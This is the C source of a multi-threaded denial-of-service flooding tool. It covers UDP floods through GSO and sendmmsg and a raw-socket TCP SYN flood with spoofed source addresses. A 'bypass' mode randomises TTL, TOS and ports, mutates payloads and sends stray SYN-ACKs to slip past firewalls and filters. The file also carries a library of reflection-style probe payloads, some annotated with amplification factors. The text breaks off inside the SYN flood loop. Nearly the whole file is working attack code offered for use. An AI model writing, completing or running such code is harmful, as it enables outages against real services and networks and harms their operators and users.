#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           8192
#define MAX_PAYLOADS        12000
#define SOCKETS_PER_THREAD  16
#define TIME_CHECK_INTERVAL 1024
#define SNDBUF_SIZE         (128 * 1024 * 1024)
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507
#ifndef UDP_SEGMENT
#define UDP_SEGMENT         103
#endif
#define SOCKET_RECYCLE_SEC  8
#define TTL_MIN             32
#define TTL_MAX             255
#define TOS_VALUES_COUNT    8
#define STATS_INTERVAL_SEC  2
#define METHOD_UDP          0
#define METHOD_TCP_SYN      1
#define METHOD_TCP_CONN     2
#define TCP_CONN_BATCH      512
#define TCP_SEND_ROUNDS     8
#ifndef MSG_FASTOPEN
#define MSG_FASTOPEN        0x20000000
#endif
#ifndef TCP_FASTOPEN
#define TCP_FASTOPEN        23
#endif

static const int TOS_VALUES[TOS_VALUES_COUNT] = {
    0x00, 0x10, 0x08, 0x04, 0x02, 0x18, 0xB8, 0x28
};

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;
    int bypass_mode;  /* 1=enable all bypass tricks */
    int method;       /* 0=UDP, 1=TCP_SYN, 2=TCP_CONN */
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
} thread_arg_t;

/* ==================== SHARED STATS (mmap) ==================== */
static volatile uint64_t *shared_pkt_count = NULL;
static volatile int *shared_running = NULL;

static void init_shared_stats(void) {
    void *mem = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (mem == MAP_FAILED) return;
    shared_pkt_count = (volatile uint64_t *)mem;
    shared_running = (volatile int *)((char *)mem + sizeof(uint64_t));
    *shared_pkt_count = 0;
    *shared_running = 1;
}

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE];
static int payload_lens[MAX_PAYLOADS];
static int total_payloads = 0;

static __thread int shuffle_table[MAX_PAYLOADS];
static __thread int shuffle_pos = 0;

/* ==================== FAST PRNG (xorshift128+) ==================== */
static __thread uint64_t s0, s1;

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (!s0) s0 = 0xdeadbeefcafe1234ULL;
    if (!s1) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0, y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

static void build_shuffle_table(void) {
    for (int i = 0; i < total_payloads; i++) shuffle_table[i] = i;
    for (int i = total_payloads - 1; i > 0; i--) {
        int j = fast_rand() % (i + 1);
        int tmp = shuffle_table[i];
        shuffle_table[i] = shuffle_table[j];
        shuffle_table[j] = tmp;
    }
    shuffle_pos = 0;
}

static inline int next_payload_idx(void) {
    if (shuffle_pos >= total_payloads) build_shuffle_table();
    return shuffle_table[shuffle_pos++];
}

/* ==================== PAYLOAD MUTATION (BYPASS) ==================== */
static __thread char mutated_buf[MAX_PACKET_SIZE];

static inline char* get_mutated_payload(int *out_len) {
    int idx = next_payload_idx();
    int len = payload_lens[idx];
    *out_len = len;
    /* XOR mutate with rotating key */
    uint64_t key = fast_rand();
    const char *src = payloads[idx];
    uint64_t *dst64 = (uint64_t *)mutated_buf;
    const uint64_t *src64 = (const uint64_t *)src;
    int chunks = len >> 3;
    for (int i = 0; i < chunks; i++) dst64[i] = src64[i] ^ key;
    for (int i = chunks << 3; i < len; i++) mutated_buf[i] = src[i] ^ (char)(key >> (i & 7));
    /* Size jitter: ±64 bytes */
    int jitter = (int)(fast_rand() % 129) - 64;
    int new_len = len + jitter;
    if (new_len < 16) new_len = 16;
    if (new_len > MAX_PACKET_SIZE) new_len = MAX_PACKET_SIZE;
    if (new_len > len) memset(mutated_buf + len, (char)fast_rand(), new_len - len);
    *out_len = new_len;
    return mutated_buf;
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {
    /* Minecraft Server List Ping */
    add_payload((const unsigned char*)"\xFE\x01", 2);
    /* Valve Source Engine Query */
    add_payload((const unsigned char*)"\xFF\xFF\xFF\xFFTSource Engine Query", 25);
    /* NTP Monlist */
    add_payload((const unsigned char*)"\x17\x00\x03\x2a\x00\x00\x00\x00", 8);
    /* DNS Standard Query */
    const unsigned char dns_flood[] = "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_flood, sizeof(dns_flood) - 1);
    /* CLDAP */
    const unsigned char cldap[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap, sizeof(cldap) - 1);
    /* SSDP */
    const char ssdp[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:ssdp:all\r\nMX:2\r\n\r\n";
    add_payload((const unsigned char*)ssdp, strlen(ssdp));
    /* HTTP Probe */
    const char http_probe[] = "GET /cdn-cgi/trace HTTP/1.1\r\nHost: example.com\r\n\r\n";
    add_payload((const unsigned char*)http_probe, strlen(http_probe));
    /* DNS ANY Query */
    const unsigned char dns_any[] = "\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06govdot\x03com\x00\x00\xFF\x00\x01";
    add_payload(dns_any, sizeof(dns_any) - 1);
    /* mDNS */
    const unsigned char mdns[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mdns, sizeof(mdns) - 1);
    /* Quake3 getstatus */
    add_payload((const unsigned char*)"\xFF\xFF\xFF\xFFgetstatus", 13);
    /* Memcached */
    add_payload((const unsigned char*)"\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n", 13);
    /* CharGEN */
    add_payload((const unsigned char*)"\x00", 1);
    /* SNMP v2c public */
    const unsigned char snmp[] = "\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x71\xb6\xe1\x0d\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00";
    add_payload(snmp, sizeof(snmp) - 1);
    /* WS-Discovery */
    const char wsd[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\" "
        "xmlns:wsa=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
        "xmlns:wsd=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
        "<soap:Header>"
        "<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>"
        "<wsa:MessageID>urn:uuid:12345678-abcd-efff-1234-abcdefabcdef</wsa:MessageID>"
        "<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>"
        "</soap:Header>"
        "<soap:Body><wsd:Probe/></soap:Body>"
        "</soap:Envelope>";
    add_payload((const unsigned char*)wsd, strlen(wsd));
    /* CoAP Discovery */
    add_payload((const unsigned char*)"\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65", 21);
    /* STUN Binding */
    add_payload((const unsigned char*)"\x00\x01\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00", 20);
    /* OpenVPN */
    add_payload((const unsigned char*)"\x38\x01\x00\x00\x00\x00\x00\x00\x00", 9);
    /* ARD Apple Remote Desktop */
    add_payload((const unsigned char*)"\x00\x14\x00\x01\x03", 5);
    /* Portmap/RPC */
    const unsigned char portmap[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap, sizeof(portmap) - 1);
    /* QUIC Initial */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0;
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08;
    add_payload(quic_init, 1200);
    /* Citrix */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);
    /* RDP over UDP */
    add_payload((const unsigned char*)"\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00", 16);
    /* Teamspeak 3 */
    add_payload((const unsigned char*)"\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02", 13);
    /* DVR/CCTV Discovery */
    add_payload((const unsigned char*)"\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00", 20);
    /* Sentinel License Manager */
    add_payload((const unsigned char*)"\x7a\x00\x00\x00\x00\x00", 6);
    /* TFTP Read Request */
    add_payload((const unsigned char*)"\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00", 20);
    /* Ubiquiti Discovery */
    add_payload((const unsigned char*)"\x01\x00\x00\x00", 4);
    /* DHCPDiscover */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; dhcp[1] = 0x01; dhcp[2] = 0x06; dhcp[3] = 0x00;
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63;
    dhcp[240] = 0x35; dhcp[241] = 0x01; dhcp[242] = 0x01;
    dhcp[243] = 0xff;
    add_payload(dhcp, 244);
    /* Wireguard Initiation */
    unsigned char wg[148];
    memset(wg, 0, sizeof(wg));
    wg[0] = 0x01;
    add_payload(wg, sizeof(wg));
    /* SIP OPTIONS */
    const char sip[] = "OPTIONS sip:test@target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:test@1.1.1.1>;tag=abcd\r\n"
        "To: <sip:test@target>\r\n"
        "Call-ID: abcdef@1.1.1.1\r\n"
        "CSeq: 1 OPTIONS\r\n"
        "Max-Forwards: 70\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((const unsigned char*)sip, strlen(sip));
    /* IPMI RMCP */
    add_payload((const unsigned char*)"\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5", 23);

    /* ===== NEW v6.0 PAYLOADS ===== */
    /* DTLS ClientHello (~47x amp) */
    unsigned char dtls[64];
    memset(dtls, 0, sizeof(dtls));
    dtls[0] = 0x16; dtls[1] = 0xfe; dtls[2] = 0xff; /* ContentType=Handshake, DTLS 1.0 */
    dtls[3] = 0x00; dtls[4] = 0x00; /* Epoch */
    dtls[11] = 0x36; /* Length */
    dtls[13] = 0x01; /* ClientHello */
    dtls[25] = 0xfe; dtls[26] = 0xff;
    add_payload(dtls, 64);
    /* NetBIOS Name Service (~4x amp) */
    const unsigned char netbios[] = "\x80\x94\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x20\x43\x4b\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x00\x00\x21\x00\x01";
    add_payload(netbios, sizeof(netbios) - 1);
    /* RADIUS Access-Request */
    unsigned char radius[44];
    memset(radius, 0, sizeof(radius));
    radius[0] = 0x01; /* Code: Access-Request */
    radius[1] = 0x01; /* ID */
    radius[2] = 0x00; radius[3] = 0x2c; /* Length */
    add_payload(radius, sizeof(radius));
    /* IKEv2 SA_INIT */
    unsigned char ikev2[112];
    memset(ikev2, 0, sizeof(ikev2));
    ikev2[0] = 0x00; /* SPI_i (8 bytes random) */
    ikev2[16] = 0x21; /* Next payload: SA */
    ikev2[17] = 0x20; /* Version 2.0 */
    ikev2[18] = 0x22; /* Exchange: IKE_SA_INIT */
    ikev2[19] = 0x08; /* Flags: Initiator */
    add_payload(ikev2, sizeof(ikev2));
    /* BACnet Who-Is (~10x amp) */
    const unsigned char bacnet[] = "\x81\x0b\x00\x0c\x01\x20\xff\xff\x00\xff\x10\x08";
    add_payload(bacnet, sizeof(bacnet) - 1);
    /* Modbus Read Holding Registers */
    const unsigned char modbus[] = "\x00\x01\x00\x00\x00\x06\x01\x03\x00\x00\x00\x0a";
    add_payload(modbus, sizeof(modbus) - 1);
    /* Kad/eDonkey Bootstrap */
    const unsigned char kad[] = "\xe4\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(kad, sizeof(kad) - 1);
    /* mDNS PTR query */
    const unsigned char mdns_ptr[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0c\x00\x01";
    add_payload(mdns_ptr, sizeof(mdns_ptr) - 1);

    /* Random junk payloads — fill remaining */
    srand(time(NULL) ^ getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        int len;
        int r = rand() % 100;
        if (r < 45)       len = MAX_PACKET_SIZE;
        else if (r < 75)  len = 1000 + (rand() % 472);
        else if (r < 90)  len = 200 + (rand() % 800);
        else               len = 64 + (rand() % 200);
        for (int j = 0; j < len; j++)
            payloads[total_payloads][j] = rand() % 256;
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== BYPASS: SOCKET SETUP ==================== */
static void apply_bypass_opts(int sock, config_t *cfg) {
    if (!cfg->bypass_mode) return;
    /* Random TTL */
    int ttl = TTL_MIN + (fast_rand() % (TTL_MAX - TTL_MIN + 1));
    setsockopt(sock, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));
    /* Random TOS/DSCP */
    int tos = TOS_VALUES[fast_rand() % TOS_VALUES_COUNT];
    setsockopt(sock, IPPROTO_IP, IP_TOS, &tos, sizeof(tos));
    /* Random source port via bind */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    src.sin_addr.s_addr = INADDR_ANY;
    src.sin_port = htons(1024 + (fast_rand() % 64511));
    bind(sock, (struct sockaddr *)&src, sizeof(src));
}

static int create_flood_socket(config_t *cfg) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return -1;
    int reuse = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(sock, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));
    int sndbuf = SNDBUF_SIZE;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    /* Non-blocking */
    int flags = fcntl(sock, F_GETFL, 0);
    if (flags >= 0) fcntl(sock, F_SETFL, flags | O_NONBLOCK);
    apply_bypass_opts(sock, cfg);
    return sock;
}

static void connect_socket(int sock, config_t *cfg) {
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    /* Port randomization for bypass */
    if (cfg->port == 0 && cfg->bypass_mode)
        target.sin_port = htons(1 + (fast_rand() % 65534));
    else
        target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);
    connect(sock, (struct sockaddr *)&target, sizeof(target));
}

static void setup_sockets(int *socks, config_t *cfg) {
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = create_flood_socket(cfg);
        if (socks[s] < 0) { socks[s] = socks[0]; continue; }
        connect_socket(socks[s], cfg);
    }
}

static void recycle_sockets(int *socks, config_t *cfg) {
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
    setup_sockets(socks, cfg);
}

/* ==================== BYPASS: RECONNECT WITH NEW PORT ==================== */
static void reconnect_random_port(int *socks, config_t *cfg) {
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        /* Rotate TTL and TOS on existing socket */
        int ttl = TTL_MIN + (fast_rand() % (TTL_MAX - TTL_MIN + 1));
        setsockopt(socks[s], IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));
        int tos = TOS_VALUES[fast_rand() % TOS_VALUES_COUNT];
        setsockopt(socks[s], IPPROTO_IP, IP_TOS, &tos, sizeof(tos));
        /* Reconnect with potentially new dest port */
        if (cfg->port == 0) {
            struct sockaddr_in target;
            target.sin_family = AF_INET;
            target.sin_port = htons(1 + (fast_rand() % 65534));
            inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);
            connect(socks[s], (struct sockaddr *)&target, sizeof(target));
        }
    }
}

/* ==================== GSO FLOOD ==================== */
static void flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];
    setup_sockets(socks, cfg);

    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buffer = (char *)malloc(total_size);
    if (!gso_buffer) return;

    /* Fill GSO buffer */
    int offset = 0;
    while (offset < total_size) {
        int idx = next_payload_idx();
        int len = payload_lens[idx];
        if (len > seg_size) len = seg_size;
        if (offset + len > total_size) len = total_size - offset;
        memcpy(gso_buffer + offset, payloads[idx], len);
        int padded = seg_size;
        if (offset + padded > total_size) padded = total_size - offset;
        if (padded > len) memset(gso_buffer + offset + len, 0, padded - len);
        offset += padded;
    }

    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    iov.iov_base = gso_buffer;
    iov.iov_len = total_size;

    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;
    uint64_t recycle_ns = (uint64_t)SOCKET_RECYCLE_SEC * 1000000000ULL;
    uint64_t last_recycle = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
    uint64_t local_pkt = 0;

    int sock_idx = 0, loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            uint64_t now_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
            if (now_ns >= end_ns) break;

            /* Socket recycling for bypass */
            if (cfg->bypass_mode && (now_ns - last_recycle >= recycle_ns)) {
                last_recycle = now_ns;
                recycle_sockets(socks, cfg);
            }

            /* Refresh GSO buffer with mutated payloads */
            offset = 0;
            while (offset < total_size) {
                if (cfg->bypass_mode) {
                    int mlen;
                    char *mpay = get_mutated_payload(&mlen);
                    if (mlen > seg_size) mlen = seg_size;
                    if (offset + mlen > total_size) mlen = total_size - offset;
                    memcpy(gso_buffer + offset, mpay, mlen);
                } else {
                    int idx = next_payload_idx();
                    int len = payload_lens[idx];
                    if (len > seg_size) len = seg_size;
                    if (offset + len > total_size) len = total_size - offset;
                    memcpy(gso_buffer + offset, payloads[idx], len);
                }
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }

            if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
            local_pkt = 0;
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;
        if (sendmsg(cur_sock, &msg, MSG_DONTWAIT) > 0)
            local_pkt += (total_size / seg_size);
    }

    if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
    free(gso_buffer);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD ==================== */
static void flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];
    setup_sockets(socks, cfg);

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;
    int adaptive_burst = burst;

    struct iovec *iov = (struct iovec *)calloc(burst, sizeof(struct iovec));
    struct mmsghdr *msgs = (struct mmsghdr *)calloc(burst, sizeof(struct mmsghdr));
    if (!iov || !msgs) return;

    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;
    uint64_t recycle_ns = (uint64_t)SOCKET_RECYCLE_SEC * 1000000000ULL;
    uint64_t last_recycle = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
    uint64_t reconnect_interval = 2000000000ULL; /* 2s TTL/port rotation */
    uint64_t last_reconnect = last_recycle;
    uint64_t local_pkt = 0;

    int sock_idx = 0, loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            uint64_t now_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
            if (now_ns >= end_ns) break;

            if (cfg->bypass_mode) {
                if (now_ns - last_recycle >= recycle_ns) {
                    last_recycle = now_ns;
                    recycle_sockets(socks, cfg);
                }
                if (now_ns - last_reconnect >= reconnect_interval) {
                    last_reconnect = now_ns;
                    reconnect_random_port(socks, cfg);
                }
            }

            if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
            local_pkt = 0;
        }

        /* Fill burst with payloads — mutated or raw */
        for (int i = 0; i < adaptive_burst; i++) {
            if (cfg->bypass_mode) {
                int mlen;
                char *mpay = get_mutated_payload(&mlen);
                if (mlen > cfg->packet_size) mlen = cfg->packet_size;
                iov[i].iov_base = mpay;
                iov[i].iov_len = mlen;
            } else {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > cfg->packet_size) len = cfg->packet_size;
                iov[i].iov_base = payloads[idx];
                iov[i].iov_len = len;
            }
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        int sent = sendmmsg(cur_sock, msgs, adaptive_burst, MSG_DONTWAIT);
        if (sent > 0) {
            local_pkt += sent;
            /* Adaptive burst: increase if all sent */
            if (sent == adaptive_burst && adaptive_burst < burst)
                adaptive_burst = adaptive_burst + (adaptive_burst >> 2);
            if (adaptive_burst > burst) adaptive_burst = burst;
        } else {
            /* Back off on error */
            if (adaptive_burst > 64) adaptive_burst = adaptive_burst >> 1;
        }
    }

    if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
    free(iov);
    free(msgs);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP CHECKSUM ==================== */
struct pseudo_header {
    uint32_t src_addr;
    uint32_t dst_addr;
    uint8_t  placeholder;
    uint8_t  protocol;
    uint16_t tcp_length;
};

static uint16_t csum(void *buf, int len) {
    uint32_t sum = 0;
    uint16_t *ptr = (uint16_t *)buf;
    while (len > 1) {
        sum += *ptr++;
        len -= 2;
    }
    if (len == 1)
        sum += *(uint8_t *)ptr;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (uint16_t)(~sum);
}

/* ==================== TCP SYN FLOOD (RAW SOCKET) ==================== */
static void flood_tcp_syn(config_t *cfg, int thread_id) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock < 0) {
        perror("[TCP_SYN] raw socket failed (need root)");
        return;
    }
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = SNDBUF_SIZE;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int flags = fcntl(sock, F_GETFL, 0);
    if (flags >= 0) fcntl(sock, F_SETFL, flags | O_NONBLOCK);

    char packet[128];
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    inet_pton(AF_INET, cfg->ip_target, &dest.sin_addr);

    char pseudo_buf[512];
    struct pseudo_header *psh = (struct pseudo_header *)pseudo_buf;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;
    uint64_t local_pkt = 0;
    int loop_count = 0;

    /* Pre-generate source IPs for spoofing */
    uint32_t src_ips[256];
    for (int i = 0; i < 256; i++)
        src_ips[i] = htonl((uint32_t)fast_rand());

    /* Common ports to hit when port=0 */
    static const uint16_t common_ports[] = {
        80, 443, 8080, 8443, 21, 22, 25, 53, 110, 143,
        993, 995, 3306, 3389, 5900, 8000, 8888, 9090
    };
    int nports = sizeof(common_ports) / sizeof(common_ports[0]);

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            uint64_t now_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
            if (now_ns >= end_ns) break;
            if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
            local_pkt = 0;
            /* Refresh spoofed source IPs */
            if (cfg->bypass_mode) {
                for (int i = 0; i < 256; i++)
                    src_ips[i] = htonl((uint32_t)fast_rand());
            }
        }

        memset(packet, 0, sizeof(packet));
        struct iphdr *iph = (struct iphdr *)packet;
        struct tcphdr *tcph = (struct tcphdr *)(packet + sizeof(struct iphdr));

        /* IP header */
        iph->ihl = 5;
        iph->version = 4;
        iph->tos = cfg->bypass_mode ? TOS_VALUES[fast_rand() % TOS_VALUES_COUNT] : 0;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
        iph->id = htons(fast_rand() & 0xFFFF);
        iph->frag_off = htons(0x4000); /* DF */
        iph->ttl = cfg->bypass_mode ? (TTL_MIN + (fast_rand() % (TTL_MAX - TTL_MIN + 1))) : 64;
        iph->protocol = IPPROTO_TCP;
        iph->check = 0;
        iph->saddr = cfg->bypass_mode ? src_ips[fast_rand() & 0xFF] : 0;
        iph->daddr = dest.sin_addr.s_addr;
        iph->check = csum(iph, sizeof(struct iphdr));

        /* TCP header — SYN */
        tcph->source = htons(1024 + (fast_rand() % 64511));
        if (cfg->port == 0)
            tcph->dest = htons(common_ports[fast_rand() % nports]);
        else
            tcph->dest = htons(cfg->port);
        tcph->seq = htonl(fast_rand() & 0xFFFFFFFF);
        tcph->ack_seq = 0;
        tcph->doff = 5;
        tcph->syn = 1;
        /* Occasionally send SYN-ACK to confuse stateful firewalls */
        if (cfg->bypass_mode && (fast_rand() % 16 == 0))
            tcph->ack = 1;
        tcph->window = htons(64240 + (fast_rand() % 1024));
        tcph->check = 0;
        tcph->urg_ptr = 0;

        /* TCP checksum with pseudo header */
        psh->src_addr = iph->saddr;
        psh->dst_addr = iph->daddr;
        psh->placeholder = 0;
        psh->protocol = IPPROTO_TCP;
        psh->tcp_length = htons(sizeof(struct tcphdr));
        memcpy(pseudo_buf + sizeof(struct pseudo_header), tcph, sizeof(struct tcphdr));
        tcph->check = csum(pseudo_buf, sizeof(struct pseudo_header) + sizeof(struct tcphdr));

        dest.sin_port = tcph->dest;
